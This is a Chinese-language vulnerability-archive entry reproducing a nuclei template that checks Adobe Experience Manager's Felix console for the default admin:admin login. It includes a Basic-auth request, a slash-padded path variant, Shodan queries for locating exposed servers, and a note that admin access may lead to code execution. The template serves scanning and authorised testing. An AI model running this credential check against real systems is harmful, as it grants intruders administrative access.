---
title: 'aem-felix-console: Adobe Experience Manager Felix Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: adobe
product: AEM Felix Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
biupoc_url: https://poc.biu.life/ti/H6mHcu9g2yLvk-0wgSvLyjMzfTIoxGbgHyTVreNu9_RWYON7m1sMwfzDjPUilbiJgimJirWyrBVUgeSSNzRP82QWBWWkZfRIxUzVtwlUogNT5CsckWujItJiww
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
- https://s4e.io/tools/adobe-experience-manager-felix-console-default-login-scanner
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/implementing/deploying/configuring/web-console
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/security/security-checklist
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-23931
---

# aem-felix-console: Adobe Experience Manager Felix Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H6mHcu9g2yLvk-0wgSvLyjMzfTIoxGbgHyTVreNu9_RWYON7m1sMwfzDjPUilbiJgimJirWyrBVUgeSSNzRP82QWBWWkZfRIxUzVtwlUogNT5CsckWujItJiww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AEM Felix Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe Experience Manager Felix Console contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations. Remote code execution may also be possible via installation of OSGI bundle.shodan: http.title:"AEM Sign In"shodan: http.component:"Adobe Experience Manager"

## PoC

```yaml
id: aem-felix-console

info:
  name: Adobe Experience Manager Felix Console - Default Login
  author: DhiyaneshDk
  severity: high
  description: Adobe Experience Manager Felix Console contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations. Remote code execution may also be possible via installation of OSGI bundle.
  reference:
    - https://github.com/0ang3el/aem-hacker/blob/master/aem_hacker.py
    - https://github.com/0ang3el/aem-rce-bundle
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:adobe:experience_manager_cloud_service:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query:
      - http.title:"AEM Sign In"
      - http.component:"Adobe Experience Manager"
    product: experience_manager_cloud_service
    vendor: adobe
  tags: default-login,misconfig,aem,adobe,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/system/console/bundles"
      - "{{BaseURL}}///system///console///bundles"

    headers:
      Authorization: Basic {{base64(username + ':' + password)}}
    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>Adobe Experience Manager Web Console - Bundles</title>"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009bf4fea628945c6e857b142a4727fd40ee730835c9d5cf02cc4cbf3c8cc7b459022100aae0f6b07a80b1d2558b3b75a536cb4601466df47d07e76fd3b19182d300a156:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-felix-console-adobe-experience-manager-felix-console-default-login.yaml`](../../pocs/2025/2025_aem-felix-console-adobe-experience-manager-felix-console-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
- https://s4e.io/tools/adobe-experience-manager-felix-console-default-login-scanner
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/implementing/deploying/configuring/web-console
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/security/security-checklist
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-23931
